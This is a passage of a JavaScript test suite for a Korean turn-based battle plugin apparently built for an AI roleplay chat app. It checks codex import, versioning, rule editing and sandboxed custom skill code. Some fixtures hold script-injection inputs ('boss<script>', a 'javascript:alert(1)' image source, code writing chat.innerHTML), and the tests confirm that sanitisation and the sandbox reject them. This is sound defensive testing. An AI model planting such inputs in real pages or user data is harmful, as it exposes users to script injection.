  const { ops } = PV.evalPassive('turnStart', { fighters: [f], turn: 1 }, f, {}, null);
  assert.equal(ops.statuses.length, 0);
  assert.ok(ops.logs.every(l => !/[<>]/.test(l)), `tags survived: ${ops.logs}`);
  assert.ok(ops.logs.includes('ok') && ops.logs.includes('zero'));
});

/* 60 */ await test('도감: 리롤하면 이전 버전이 남고 되돌릴 수 있다 · 보관하면 전투에서 빠진다 · 내보내기 파일을 다시 읽는다', async () => {
  const book = {};
  const cx = G.codexBook(() => book);
  const mk = (name, tier, skill) => { const sh = C.normalizeSheet({ name, tier, hp: 400, sp: 80, stats: { STR: 40 }, skills: [`${skill}: 물리 60`] }, PROFILE, { side: 'enemy' }); delete sh.side; return sh; };
  cx.put({ id: 'a1', name: '레아', concept: '창술사', sheet: { ...mk('레아', 'C', '찌르기'), portrait: { src: 'https://example.com/a.png' } } });
  assert.equal((book.a1.versions ?? []).length, 0);
  cx.put({ ...book.a1, sheet: { ...book.a1.sheet } });                       // same build → no version
  assert.equal(book.a1.versions.length, 0);
  cx.put({ id: 'a1', name: '레아', sheet: { ...mk('레아', 'A', '빙창'), portrait: { src: 'https://example.com/a.png' } } }); // reroll
  assert.equal(book.a1.versions.length, 1);
  assert.equal(book.a1.versions[0].sheet.skills[0].name, '찌르기');
  assert.equal(book.a1.versions[0].sheet.portrait, undefined, 'pictures are not copied into every version');
  for (let i = 0; i < 8; i++) cx.put({ id: 'a1', name: '레아', sheet: mk('레아', 'A', `기술${i}`) });
  assert.equal(book.a1.versions.length, 5, 'kept versions are capped');
  const before = book.a1.sheet.skills[0].name;
  const back = cx.restore('a1', 0);
  assert.equal(back.sheet.skills[0].name, '기술6');
  assert.equal(book.a1.versions[0].sheet.skills[0].name, before, 'the replaced sheet is kept, so restore can be undone');
  assert.equal(book.a1.versions.length, 5);
  assert.equal(cx.restore('a1', 99), null);
  // archive: gone from everything that plays, still listed in the archive, restorable
  const deps = { codex: cx };
  assert.ok(G.codexFind(deps, '레아'));
  cx.archive('a1', true);
  assert.equal(G.codexFind(deps, '레아'), null);
  assert.equal(cx.list().length, 0); assert.equal(cx.archived().length, 1); assert.equal(cx.all().length, 1);
  cx.archive('a1', false);
  assert.ok(G.codexFind(deps, '레아'));
  // export file → import
  const file = JSON.stringify({ battletale: 1, type: 'codex', entries: [
    { name: '모르간', concept: 'x'.repeat(900), role: 'boss<script>', sheet: { ...mk('모르간', 'S', '멸살'), codexId: 'zzz', side: 'ally', portrait: { src: 'javascript:alert(1)' }, customPassive: { name: 'p', code: `chat.innerHTML = 'x'`, enabled: true } } },
    { name: '', sheet: {} }, { name: '깨진', sheet: 'nope' },
  ] });
  const list = G.importedEntries(file);
  assert.equal(list.length, 1);
  assert.equal(list[0].concept.length, 400);
  assert.equal(list[0].role, undefined, 'no fixed part is kept');
  assert.equal(list[0].sheet.portrait, undefined, 'only data:image / https pictures are imported');
  assert.equal(list[0].sheet.codexId, undefined); assert.equal(list[0].sheet.side, undefined);
  const PV = await import(here + 'passive.js');
  assert.equal(PV.compilePassive(list[0].sheet.customPassive.code).fn, null, 'imported code still has to pass the sandbox');
  for (const bad of ['not json', '{"entries":[]}', '{"battletale":1,"entries":[{"name":"x"}]}', '[1,2]']) assert.throws(() => G.importedEntries(bad), undefined, bad);
});

/* 61 */ await test('패널에 그림 이모지가 없다 · 도감에 보관함/이전 버전/내보내기가 보인다', async () => {
  const els = {}; const handlers = [];
  const mk = id => ({ id, innerHTML: '', style: {}, value: '', dataset: {}, classList: { s: new Set(), toggle(c, on) { (on ?? !this.s.has(c)) ? this.s.add(c) : this.s.delete(c); }, add(c) { this.s.add(c); }, remove(c) { this.s.delete(c); }, contains(c) { return this.s.has(c); } }, addEventListener(t, fn) { if (t === 'click' && fn.name === 'onClick') handlers.push(fn); }, querySelector: () => null, querySelectorAll: () => [], appendChild() {}, setAttribute() {} });
  globalThis.document = { getElementById: id => els[id] ?? null, createElement: () => mk('x'), body: { appendChild(e) { els[e.id] = e; } }, querySelector: () => null };
  const ui = await import(here + 'ui.js?emoji');
  const s = freshParty(); s.companions = [];
  s.player.customPassive = { name: '검기 축적', desc: '스택', code: `if (ctx.hook === 'afterAttack') fx.flag('n', 1);`, enabled: true, valid: true };
  const sheet = n => { const sh = C.normalizeSheet({ name: n, tier: 'C', hp: 300, sp: 60, skills: ['베기: 물리 50'] }, PROFILE, { side: 'enemy' }); delete sh.side; return sh; };
  const all = [{ id: 'k1', name: '레아', role: 'rival', sheet: sheet('레아'), versions: [{ at: 1, sheet: sheet('레아') }] }, { id: 'k2', name: '옛 자객', archived: 1, sheet: sheet('옛 자객') }];
  const calls = [];
  const api = { state: () => s, settings: () => ({ ...SET, playMode: 'panel' }), busy: () => false, ui: {}, toast: () => {}, trace: () => [{ t: 1, kind: 'aux', title: 't', detail: 'd' }],
    codex: () => all.filter(e => !e.archived), codexArchived: () => all.filter(e => e.archived), rosterOf: e => e.sheet, hasRoster: () => false,
    archiveCodex: (id, on) => calls.push(['archive', id, on]), restoreCodexVersion: (id, i) => calls.push(['ver', id, i]), exportCodex: id => calls.push(['export', id]) };
  ui.mountPanel(api); ui.togglePanel(true);
  const panel = Object.values(els).find(e => e.id === 'bt-panel');
  const click = (act, v, more = {}) => handlers.at(-1)({ target: { closest: () => ({ dataset: { act, v, ...more }, tagName: 'BUTTON' }) }, preventDefault() {} });
  globalThis.confirm = () => true;
  const EMOJI = /\p{Emoji_Presentation}|\p{Extended_Pictographic}\uFE0F|[⚔⚙⚠⚡✨⚖☠⏳]/u;
  const clean = label => { const m = panel.innerHTML.match(EMOJI); assert.equal(m, null, `emoji "${m?.[0]}" on ${label}: …${panel.innerHTML.slice(Math.max(0, (m?.index ?? 0) - 60), (m?.index ?? 0) + 20)}`); };
  click('tab', 'battle'); clean('battle');
  click('tab', 'sheet'); clean('sheet');
  click('sheet-mode', 'edit'); clean('sheet edit'); click('sheet-mode', 'ai'); clean('sheet ai'); click('sheet-mode', 'view');
  click('tab', 'codex'); clean('codex');
  assert.ok(panel.innerHTML.includes('보관함') && panel.innerHTML.includes('옛 자객'), 'archive list missing');
  assert.ok(panel.innerHTML.includes('data-act="codex-import"') && panel.innerHTML.includes('data-act="codex-export"'));
  click('codex-archive', 'k1', { on: '1' }); click('codex-export', 'k1');
  click('codex-open', 'k1'); clean('codex view');
  assert.ok(panel.innerHTML.includes('이전 버전') && panel.innerHTML.includes('data-act="codex-ver"'), 'version list missing');
  click('codex-ver', 'k1', { i: '0' });
  click('cx-mode', 'edit'); clean('codex edit'); click('cx-mode', 'ai'); clean('codex ai'); click('codex-back');
  assert.deepEqual(calls, [['archive', 'k1', true], ['export', 'k1'], ['ver', 'k1', 0]]);
  click('tab', 'battle'); click('settings-open');
  for (const page of ['set', 'rules', 'trace']) { click('sd-page', page); clean(`drawer ${page}`); }
  click('settings-close');
  G.beginBattle(s, { mode: 'party', enemies: [{ name: '고블린', hp: 200, skills: ['몽둥이: 물리 50'] }], allies: [] }, { originIndex: 0, originHash: 'x', settings: { ...SET, playMode: 'panel' } });
  ui.refreshPanel(); clean('battle (party)');
});

/* 62 */ await test('스토리 성장: 스윕·재생성은 이전 버전의 변경을 되돌린 뒤 적용 · 동료 강화 · 등급 상한 · 전체 스킬 문법', () => {
  const s = freshParty(); s.companions = [{ ...C.normalizeSheet({ name: '서윤', tier: 'C', hp: 400, sp: 80, skills: ['화염방사: 마법 70 화염'] }, PROFILE, { side: 'ally' }), id: 'c1' }];
  const pow = (who, n) => who.skills.find(k => k.name === n)?.power;
  const base = s.player.skills[0];
  // learn with the full line keeps the real name
  let done = G.applyChanges(s, P.parseChange('skill: 빙결창: magic 70 ice (얼음 창)'));
  assert.ok(s.player.skills.some(k => k.name === '빙결창'), `learned name wrong: ${s.player.skills.map(k => k.name)} / ${done}`);
  // companion upgrade by leading name
  const c0 = pow(s.companions[0], '화염방사');
  G.applyChanges(s, P.parseChange('upgrade: 서윤 화염방사 power +10'));
  assert.equal(pow(s.companions[0], '화염방사'), c0 + 10, 'companion skill not upgraded');
  // stacking +10 forever stops at the rank budget
  for (let i = 0; i < 25; i++) G.applyChanges(s, P.parseChange(`upgrade: ${base.name} power +10`));
  const capped = pow(s.player, base.name);
  assert.ok(capped < 160, `rank C skill grew to ${capped}`);
  // unknown skill is reported, not silently ignored
  done = G.applyChanges(s, P.parseChange('upgrade: 없는기술 power +10'));
  assert.ok(done.some(x => x.includes('강화 대상 없음')));
  // swipe: same message index, new text → previous version's changes are undone first
  const stat0 = s.player.stats.STR, inv0 = JSON.stringify(s.inventory);
  G.beginChanges(s, 9); G.applyChanges(s, P.parseChange('stat: STR +3\nitem: 포션 +2'));
  assert.equal(s.player.stats.STR, stat0 + 3);
  assert.equal(G.rollbackChanges(s, 9), true);
  G.beginChanges(s, 9); G.applyChanges(s, P.parseChange('stat: STR +3\nitem: 포션 +2'));
  assert.equal(s.player.stats.STR, stat0 + 3, 'a reroll stacked the same growth twice');
  assert.equal(G.rollbackChanges(s, 8), false, 'only the newest message is rolled back');
  G.rollbackChanges(s, 9);
  assert.equal(s.player.stats.STR, stat0); assert.equal(JSON.stringify(s.inventory), inv0);
});

/* 63 */ await test('고유 부가효과: 다단히트에선 firstHit으로 한 번만 쌓이고, 실행 오류는 기록만 하고 전투는 계속된다', async () => {
  const PV = await import(here + 'passive.js');
  const multi = hero();
  multi.skills = [C.normalizeSkill({ name: '연속 베기', kind: 'physical', power: 30, hits: 3, acc: 100 }, { maxSp: 120 })];
  multi.customPassive = PV.normalizeCustomPassive({ name: '연격', code: `if (ctx.hook === 'afterAttack' && ctx.firstHit) fx.flag('n', (ctx.mem.n || 0) + 1);\nif (ctx.hook === 'afterAttack') fx.flag('all', (ctx.mem.all || 0) + 1);` });
  const foe = C.normalizeSheet({ name: '허수아비', tier: 'C', hp: 9000, sp: 0, stats: { END: 10 }, skills: ['가만히: 강화'] }, PROFILE, { side: 'enemy' });
  let b = E.createBattle({ party: [multi], enemies: [foe], profile: PROFILE, seed: 'cp-hits', customPassives: true });
  const me = b.fighters.find(f => f.isPlayer), t = b.fighters.find(f => f.side === 'enemy');
  const r1 = E.resolveTurn(b, [{ actor: 'player', type: 'skill', skill: '연속 베기', target: t.id }]);
  const p = r1.battle.fighters.find(f => f.isPlayer).pstate;
  assert.equal(p.n, 1, `firstHit stack should be 1 per action (got ${p.n})`);
  assert.ok(p.all >= 2, `every hit should still fire (got ${p.all})`);
  // runtime error
  const bad = hero();
  bad.customPassive = { name: '버그', enabled: true, valid: true, code: `if (ctx.hook === 'turnStart') fx.log(ctx.target.name);` };
  const b2 = E.createBattle({ party: [bad], enemies: [C.normalizeSheet({ name: '적', tier: 'C', hp: 500, skills: ['때리기: 물리 40'] }, PROFILE, { side: 'enemy' })], profile: PROFILE, seed: 'cp-err', customPassives: true });
  const r = E.resolveTurn(b2, [{ actor: 'player', type: 'defend' }]);
  const pb = r.battle.fighters.find(f => f.isPlayer);
  assert.equal(pb.pstate.__err?.hook, 'turnStart', 'runtime error was not recorded');
  assert.ok(/null|undefined/.test(pb.pstate.__err.msg));
  assert.ok(r.battle.turn >= 2, 'battle must keep going');
});

/* 64 */ await test('상태창의 등급 이름이 등급표에 없어도 낮아지지 않는다: AI가 매핑하고 별칭으로 기억', async () => {
  // newline status windows and hidden-by-regex ranks are read from raw text
  assert.deepEqual(P.readStatTag('<stat>\n- **등급**: 도미누스\nHP: 900/900\n</stat>', 'stat'), { 등급: '도미누스', HP: '900/900' });
  assert.equal(P.statedRankIn(['평범한 대화', '<div class="status">이름: 카인<br>등급: 도미누스<br>HP: 1</div>']), '도미누스');
  assert.equal(P.statedRankIn(['등급: 없음']), '');
  const s = G.stateOf({}); s.profile = C.normalizeProfile({ stats: ['STR', 'INT', 'AGI', 'END', 'SEN', 'LUK'], tiers: ['D', 'C', 'B', 'A', 'S'].map((name, i) => ({ name, hp: [300 + i * 300, 500 + i * 400], sp: [50, 100 + i * 50], stat: [25 + i * 30, 50 + i * 50] })) });
  let asked = null;
  const deps = {
    persona: () => ({ name: '카인', text: '제국 최강의 기사.' }), statFields: () => ({ 등급: '도미누스', HP: '900/900' }), statedRank: () => '도미누스',
    auxReady: () => true, toast: () => {}, trace: () => {}, lore: async () => '', settings: () => ({ autoKit: false }), cache: { set: () => {} },
    auxJson: async msgs => { asked = msgs.map(m => m.content).join('\n'); return { tier: 'S', tierReason: '도미누스는 최상위', stats: { STR: 300 }, skills: ['검격: 물리 90'] }; },
  };
  const top = PROFILE.tiers.at(-1).name;
  const sh = await G.ensurePlayer(s, deps, { force: true });
  assert.ok(/STATED RANK[\s\S]*도미누스/.test(asked), 'the stated rank must reach the aux prompt');
  assert.ok(!/FIXED by the user/.test(asked), 'an unknown rank must not be pinned as-is');
  assert.equal(sh.tier, 'S', `tier came out ${sh.tier}`);
  assert.ok(sh.maxHp >= 900);
  assert.ok(s.profile.tiers.find(t => t.name === 'S').aliases.includes('도미누스'), 'mapping not remembered');
  assert.equal(C.tierOf(s.profile, '도미누스').name, 'S');
  // from now on the status window pins it directly
  asked = null;
  const sh2 = await G.ensurePlayer(s, { ...deps, auxJson: async msgs => { asked = msgs.map(m => m.content).join('\n'); return { tier: 'C', stats: {}, skills: [] }; } }, { force: true });
  assert.equal(sh2.tier, 'S', 'known alias must pin the tier');
  assert.ok(/FIXED by the user/.test(asked));
  void top;
});

/* 65 */ await test('룰 직접 편집: 텍스트 ↔ 룰 왕복, 상성표 문법, 잘못된 입력은 읽을 수 있는 오류', () => {
  const base = C.normalizeProfile({ name: '검술 세계', stats: ['STR', 'AGI', 'END'], elements: ['화염', '물', '얼음'],
    tiers: [{ name: '견습', hp: [100, 200], sp: [20, 50], stat: [10, 20], desc: '입문' }, { name: '기사', hp: [300, 500], sp: [50, 100], stat: [30, 50], aliases: ['B랭크'] }],
    chart: { fire: { ice: 2, water: 0.5 } } });
  const t = C.rulesToText(base);
  assert.ok(t.tiers.includes('기사 | HP 300~500') && t.tiers.includes('별칭: B랭크'));
  const back = C.rulesFromText(base, t);
  assert.deepEqual(back.tiers.map(x => [x.name, x.hp, x.aliases ?? []]), base.tiers.map(x => [x.name, x.hp, x.aliases ?? []]));
  assert.deepEqual(back.chart, base.chart, 'chart must survive a round trip');
  const edited = C.rulesFromText(base, { ...t, tiers: t.tiers + '\n도미누스 | HP 2000~4000 | SP 300~500 | 스탯 200~300 | 별칭: 황제급 | 정점', chart: '화염 → 강함: 얼음 · 무효: 물\n물 → 강함: 화염' });
  assert.equal(edited.tiers.at(-1).name, '도미누스');
  assert.deepEqual(edited.tiers.at(-1).stat, [200, 300]);
  assert.equal(C.tierOf(edited, '황제급').name, '도미누스');
  assert.equal(edited.chart.fire.water, 0); assert.equal(edited.chart.water.fire, 2);
  for (const bad of [{ ...t, stats: 'STR' }, { ...t, tiers: '' }, { ...t, chart: '화염 강함 얼음' }, { ...t, chart: '화염 → 셈: 얼음' }]) assert.throws(() => C.rulesFromText(base, bad), /스탯|등급|상성표/);
});

/* 66 */ await test('기술·타입 색: 룰마다 따로 · 세계관은 룰이 속성마다 고른 색 · 화면끼리 같은 색', async () => {
  const PK = await import(here + 'pkui.js');
  const world = C.normalizeProfile({ elements: ['화염', '성광', '혼돈'], colors: { 화염: '주황', 성광: '황금' } });
  PK.setColorContext(world);
  assert.equal(PK.typeHex(C.elementId('화염')), PK.SWATCHES.주황, 'the rule set picks the colour');
  assert.equal(PK.typeHex(C.elementId('성광')), PK.SWATCHES.황금);
  assert.equal(PK.typeHex(C.elementId('혼돈')), PK.SWATCHES.먹색, 'no pick: coloured by meaning');
  assert.ok(Object.values(PK.SWATCHES).includes(PK.typeHex('크르르')), 'unknown names still use a swatch');
  assert.equal(PK.TYPE_HEX.light, PK.typeHex('light'));
  const fireWorld = PK.typeHex('fire');
  PK.setColorContext(C.setTypeSystem(world, 'pokemon'));
  assert.notEqual(PK.typeHex('fire'), fireWorld, 'Pokémon rules use their own type colours');
  assert.notEqual(PK.typeHex('fairy'), PK.typeHex('light', 'world'));
  assert.ok(PK.tdot('fire', '불꽃').includes(`background:${PK.typeHex('fire')}`));
  // rule editor round trip
  const txt = C.rulesToText(world);
  assert.match(txt.colors, /화염: 주황/);
  const ed = C.rulesFromText(world, { ...txt, colors: '화염: 핏빛, 혼돈: 보라' });
  assert.equal(ed.colors[C.elementId('혼돈')], '보라');
  PK.setColorContext(null);
});

/* 67 */ await test('전투 서술: 포켓몬 대사 없이 일반 서술 · 파티전 상한 표시와 초과 인원 기록', async () => {
  const N = await import(here + 'narrate.js');
  const lines = N.pkLines([{ t: 'sendout', side: 'ally', who: '레아' }, { t: 'switch', side: 'ally', who: '레아', to: '틸' }, { t: 'hit', who: 'a', target: 'b', eff: 'super', crit: true }, { t: 'end', result: 'lose' }, { t: 'use', who: '카인', skill: '검격' }]);
  const all = lines.join('\n');
  assert.doesNotMatch(all, /가라!|돌아와|눈앞이 캄캄|효과가 굉장|급소에 맞았다/);
  assert.match(all, /카인이 검격을 펼쳤다/);
  assert.equal(G.LIMITS.allies, 4); assert.equal(G.LIMITS.enemies, 8);
  const spec = P.parseBattleBody(JSON.stringify({ enemies: Array.from({ length: 11 }, (_, i) => `적${i}`), allies: Array.from({ length: 6 }, (_, i) => `아군${i}`) }));
  assert.equal(spec.enemies.length, 8); assert.equal(spec.allies.length, 4);
  assert.deepEqual(spec.trimmed, { enemies: 3, allies: 2 });
});

/* 68 */ await test('전투 메시지: 광역기처럼 줄이 많은 장면도 한 줄도 빠지지 않고, 빠른 연타는 한 번으로', async () => {
  const N = await import(here + 'narrate.js');
  const els = {}; const handlers = [];
  const mk = id => ({ id, innerHTML: '', style: {}, value: '', dataset: {}, classList: { s: new Set(), toggle(c, on) { (on ?? !this.s.has(c)) ? this.s.add(c) : this.s.delete(c); }, add(c) { this.s.add(c); }, remove(c) { this.s.delete(c); }, contains(c) { return this.s.has(c); } }, addEventListener(t, fn) { if (t === 'click' && fn.name === 'onClick') handlers.push(fn); }, querySelector: () => null, querySelectorAll: () => [], appendChild() {}, setAttribute() {} });
  globalThis.document = { getElementById: id => els[id] ?? null, createElement: () => mk('x'), body: { appendChild(e) { els[e.id] = e; } }, querySelector: () => null };
  const ui = await import(here + 'ui.js?play');
  const s = freshParty('aoe'); s.companions = [];
  s.player.skills = [C.normalizeSkill({ name: '폭풍 참격', kind: 'physical', power: 60, target: 'enemies', acc: 100 }, { maxSp: 999 })];
  s.player.sp = s.player.maxSp = 999;
  const foes = ['고블린A', '고블린B', '고블린C', '고블린D', '고블린E'].map(n => ({ name: n, hp: 30, stats: { END: 1, AGI: 1 }, skills: ['찌르기: 물리 10'] }));
  G.beginBattle(s, { mode: 'party', enemies: foes, allies: [] }, { originIndex: 0, originHash: 'x', settings: { ...SET, playMode: 'panel' } });
  s.battle.history.push({ turn: 0, events: [] });
  const api = { state: () => s, settings: () => ({ ...SET, playMode: 'panel', autoPlay: '0' }), busy: () => false, ui: {}, toast: () => {}, trace: () => [], codex: () => [], codexArchived: () => [], rosterOf: e => e.sheet, hasRoster: () => false };
  ui.mountPanel(api); ui.togglePanel(true);
  const panel = Object.values(els).find(e => e.id === 'bt-panel');
  const st = s.battle.st;
  ui.beginTurn();
  const r = E.resolveTurn(st, [{ actor: 'player', type: 'skill', skill: '폭풍 참격' }]);
  const all = N.pkLines(r.events);
  assert.ok(all.length > 5, `need a long turn to test paging (got ${all.length}: ${all.join(' / ')})`);
  ui.endTurn(r.events);
  assert.ok(api.ui.steps.some(x => x.lines.length > 4), 'the turn must contain a step longer than one page');
  const tap = () => handlers.at(-1)({ target: { closest: () => ({ dataset: { act: 'pk:next' }, tagName: 'DIV' }) }, preventDefault() {}, stopPropagation() {} });
  const seen = [];
  for (let guard = 0; guard < 60; guard++) {
    ui.refreshPanel();
    const m = /<div class="pk-msg talk"[^>]*>([\s\S]*?)<span class="pk-arrow">/.exec(panel.innerHTML);
    if (!m) break;
    seen.push(...[...m[1].matchAll(/<div>([\s\S]*?)<\/div>/g)].map(x => x[1].replace(/<[^>]+>/g, '').replace(/&amp;/g, '&').replace(/&#39;/g, "'").replace(/&quot;/g, '"').replace(/&lt;/g, '<').replace(/&gt;/g, '>')));
    api.ui.lastTap = 0; tap();
  }
  const esc = l => l;
  assert.deepEqual(seen.map(esc), all.filter(l => !/^\s*$/.test(l)), 'every line must be shown, in order');
  // the live order strip shows who acts this turn
  // double tap guard: two taps at once advance one page
  ui.endTurn(r.events); ui.refreshPanel();
  const before = `${api.ui.stepPos}.${api.ui.linePos}`;
  api.ui.lastTap = 0; tap(); tap();
  assert.notEqual(`${api.ui.stepPos}.${api.ui.linePos}`, before);
  const once = `${api.ui.stepPos}.${api.ui.linePos}`;
  api.ui.lastTap = 0; ui.endTurn(r.events); tap();
  assert.equal(`${api.ui.stepPos}.${api.ui.linePos}`, once, 'a double tap must count once');
});

/* 69 */ await test('상태창 자동 감지: 설정 태그가 아니어도 봇의 상태창 모양을 찾아 읽는다', () => {
  assert.equal(P.detectStatTag(['<status>\n이름: 카인\n등급: 도미누스\nHP: 900/900\nMP: 300/300\n</status>']), 'status');
  assert.equal(P.detectStatTag(['<상태창>체력: 80/100 | 기력: 30/50 | 위치: 숲</상태창>']), '상태창');
  assert.equal(P.detectStatTag(['<think>a: b\nc: d\nHP: 3</think>', '<div>HP: 1 | MP: 2 | 등급: 3</div>', '대화만']), '');
  assert.equal(P.detectStatTag(['<memo>장소: 숲\n날씨: 맑음\n시간: 밤</memo>']), '', 'needs a health/resource/rank field');
});

/* 70 */ await test('기술별 AI 부가효과: 그 기술을 쓸 때만 발동 · 보조기(onUse)도 동작 · 시트 저장 후에도 유지', async () => {
  const PV = await import(here + 'passive.js');
  const fxCode = `if (ctx.hook === 'onUse') fx.flag('used', (ctx.mem.used || 0) + 1);\nif (ctx.hook === 'beforeAttack' && ctx.firstHit) fx.dmgMul(1.2, '각인');`;
  const raw = { name: '각인 베기', kind: 'physical', power: 60, acc: 100, customFx: { name: '각인', desc: '쓸 때마다 각인', code: fxCode, enabled: true, valid: true } };
  const k = C.normalizeSkill(raw, { maxSp: 200 });
  assert.equal(k.customFx?.code, fxCode, 'normalizeSkill must keep the coded effect');
  assert.equal(PV.testPassive(k.customFx, { skill: k }).ok, true);
  const me = hero();
  me.skills = [k, C.normalizeSkill({ name: '평범한 찌르기', kind: 'physical', power: 60, acc: 100 }, { maxSp: 200 }), C.normalizeSkill({ name: '기합', kind: 'buff', target: 'self', stages: { pow: 1 }, customFx: { name: '집중', code: `if (ctx.hook === 'onUse') fx.flag('focus', true);`, enabled: true } }, { maxSp: 200 })];
  me.sp = me.maxSp = 300;
  const foe = C.normalizeSheet({ name: '허수아비', tier: 'C', hp: 9000, stats: { END: 10 }, skills: ['가만히: 강화'] }, PROFILE, { side: 'enemy' });
  const b0 = E.createBattle({ party: [me], enemies: [foe], profile: PROFILE, seed: 'sfx', customPassives: true });
  const t = b0.fighters.find(f => f.side === 'enemy');
  let r = E.resolveTurn(b0, [{ actor: 'player', type: 'skill', skill: '평범한 찌르기', target: t.id }]);
  assert.equal(r.battle.fighters.find(f => f.isPlayer).pstate.used, undefined, 'another skill must not run this code');
  r = E.resolveTurn(r.battle, [{ actor: 'player', type: 'skill', skill: '각인 베기', target: t.id }]);
  const p1 = r.battle.fighters.find(f => f.isPlayer).pstate;
  assert.equal(p1.used, 1, 'onUse must fire once for the skill');
  assert.ok(r.events.some(e => e.t === 'passive' && e.name === '각인'), 'the effect shows in the log under its name');
  r = E.resolveTurn(r.battle, [{ actor: 'player', type: 'skill', skill: '기합' }]);
  assert.equal(r.battle.fighters.find(f => f.isPlayer).pstate.focus, true, 'non-damaging skills run onUse too');
  // chat switch off → nothing runs
  const off = E.createBattle({ party: [me], enemies: [foe], profile: PROFILE, seed: 'sfx2', customPassives: false });
  const r2 = E.resolveTurn(off, [{ actor: 'player', type: 'skill', skill: '각인 베기', target: off.fighters.find(f => f.side === 'enemy').id }]);
  assert.equal(r2.battle.fighters.find(f => f.isPlayer).pstate.used, undefined);
  // the sandbox rules are the same as for passives
  assert.equal(PV.testPassive({ code: `chat.innerHTML = 'x'` }, { skill: k }).ok, false);
});

/* 71 */ await test('스탯: 세계관 스탯이 어떤 전투 스탯에 쓰이는지 알 수 있고, 행운이 상태이상 확률에도 쓰인다', () => {
  const p = C.normalizeProfile({ stats: ['STR', 'INT', 'AGI', 'END', 'SEN', 'LUK', 'CHA'] });
  const roles = C.statRoles(p);
  assert.deepEqual(roles.STR, ['pow']); assert.deepEqual(roles.LUK, ['luk']); assert.deepEqual(roles.CHA, []);
  assert.ok(roles.INT.includes('mag') && roles.INT.includes('res'));
  const run = luk => {
    const me = hero(); me.stats.LUK = luk;
    me.skills = [C.normalizeSkill({ name: '독침', kind: 'physical', power: 10, acc: 100, status: { id: 'poison', chance: 50 } }, { maxSp: 200 })];
    let n = 0;
    for (let i = 0; i < 120; i++) {
      const foe = C.normalizeSheet({ name: '표적', tier: 'C', hp: 9000, stats: { END: 40, LUK: 40 }, skills: ['가만히: 강화'] }, PROFILE, { side: 'enemy' });
      const b = E.createBattle({ party: [me], enemies: [foe], profile: PROFILE, seed: `luk${luk}:${i}` });
      const r = E.resolveTurn(b, [{ actor: 'player', type: 'skill', skill: '독침', target: b.fighters.find(f => f.side === 'enemy').id }]);
      if (r.events.some(e => e.t === 'status' && e.status === 'poison')) n++;
    }
    return n;
  };
  const lucky = run(160), unlucky = run(10);
  assert.ok(lucky > unlucky + 15, `luck should tilt status chance (lucky ${lucky} vs unlucky ${unlucky} of 120)`);
});

/* 72 */ await test('기술 계수: 포켓몬식으로 어떤 스탯으로 때리고 무엇으로 막는지 정하고 보여 준다', () => {
  const p = C.normalizeProfile({ stats: [{ key: 'STR', label: '힘' }, { key: 'AGI', label: '민첩' }, { key: 'END', label: '인내' }, { key: 'LUK', label: '운' }, 'INT', 'SEN'] });
  const flurry = C.normalizeSkill({ name: '질풍 연격', kind: 'physical', power: 70, scale: '물공 60 + 속도 40 / 방어' });
  assert.deepEqual(flurry.scale, { atk: { pow: 0.6, spd: 0.4 }, def: 'def' });
  assert.match(C.formulaText(flurry, p), /물공\(힘\) 60% \+ 속도\(민첩\) 40% · 막는 쪽 = 상대 방어\(인내\)/);
  assert.equal(C.normalizeSkill({ name: '평타', kind: 'physical', power: 60, scale: 'pow/def' }).scale, undefined, 'the default needs no coefficients');
  const line = C.skillLine(flurry);
  assert.deepEqual(C.normalizeSkill(`질풍 연격: ${line}`).scale, flurry.scale, 'coefficients survive the text editor');
  // the engine really uses them: a lucky shot hits harder with more luck, a normal shot does not care
  const shot = (luk, scale) => {
    const me = hero(); me.stats.LUK = luk;
    me.skills = [C.normalizeSkill({ name: '사격', kind: 'physical', power: 80, acc: 100, ...(scale ? { scale } : {}) }, { maxSp: 200 })];
    const foe = C.normalizeSheet({ name: '과녁', tier: 'C', hp: 99999, stats: { END: 50, AGI: 50 }, skills: ['가만히: 강화'] }, PROFILE, { side: 'enemy' });
    const b = E.createBattle({ party: [me], enemies: [foe], profile: PROFILE, seed: 'coef' });
    const t = b.fighters.find(f => f.side === 'enemy');
    return E.rawDamage(b, b.fighters.find(f => f.isPlayer), t, me.skills[0], { rand: 1 });
  };
  assert.ok(shot(200, { atk: { luk: 1 } }) > shot(20, { atk: { luk: 1 } }) * 2, 'luck-scaled skill must scale with luck');
  assert.equal(Math.round(shot(200)), Math.round(shot(20)), 'a plain skill ignores luck');
});

/* 73 */ await test('캐릭터를 만들 때 고유 부가효과와 기술 효과를 한 번에 코딩해 시트에 붙인다 (실패한 조각만 빠짐)', async () => {
  const s = G.stateOf({}); s.profile = PROFILE;
  const calls = [];
  const deps = {
    persona: () => ({ name: '카인', text: '불꽃 검사. 화상을 쌓아 터뜨린다.' }), statFields: () => null, statedRank: () => '',
    auxReady: () => true, toast: () => {}, trace: () => {}, lore: async () => '', settings: () => ({}), cache: { set: () => {} },
    auxJson: async msgs => {
      const text = msgs.map(m => m.content).join('\n');
      calls.push(text);
      if (/combat kit/.test(text)) return {
        passive: { name: '잔불', desc: '화상 걸린 적에게 피해 증가', code: "if (ctx.hook === 'beforeAttack' && ctx.hasStatus('target', 'burn')) fx.dmgMul(1.15, '잔불');" },
        skills: [
          { skill: '불꽃 베기', name: '불씨', desc: '쓰면 스택', code: "if (ctx.hook === 'onUse') fx.flag('ember', (ctx.mem.ember || 0) + 1);" },
          { skill: '없는 기술', name: 'x', code: "fx.log('x')" },
          { skill: '폭염', name: '폭발', code: "chat.innerHTML = 'x'" },
        ] };
      return { tier: 'C', kit: { passive: '화상 걸린 적에게 강해진다', twists: { '불꽃 베기': '쓸 때마다 불씨를 쌓는다' } }, stats: { STR: 60 }, skills: ['불꽃 베기: 물리 70 화염 화상30%', '폭염: 마법 80 화염'] };
    },
  };
  const sh = await G.ensurePlayer(s, deps, { force: true });
  assert.equal(calls.length, 3, `sheet call + kit call + one retry for the failed pieces (got ${calls.length})`);
  assert.match(calls[1], /Passive: 화상 걸린 적에게 강해진다/);
  assert.match(calls[1], /Skill "불꽃 베기": 쓸 때마다 불씨를 쌓는다/);
  assert.equal(sh.customPassive?.name, '잔불');
  assert.equal(sh.skills.find(k => k.name === '불꽃 베기').customFx?.name, '불씨');
  assert.equal(sh.skills.find(k => k.name === '폭염').customFx, undefined, 'a piece that fails the sandbox is left out');
  // a text revision keeps the coded kit and does not call the kit coder again
  calls.length = 0;
  const sh2 = await G.ensurePlayer(s, deps, { force: true, instruction: '이름 더 멋있게' });
  assert.equal(calls.filter(c => /combat kit/.test(c)).length, 0);
  assert.equal(sh2.customPassive?.name, '잔불');
  assert.equal(sh2.skills.find(k => k.name === '불꽃 베기')?.customFx?.name, '불씨');
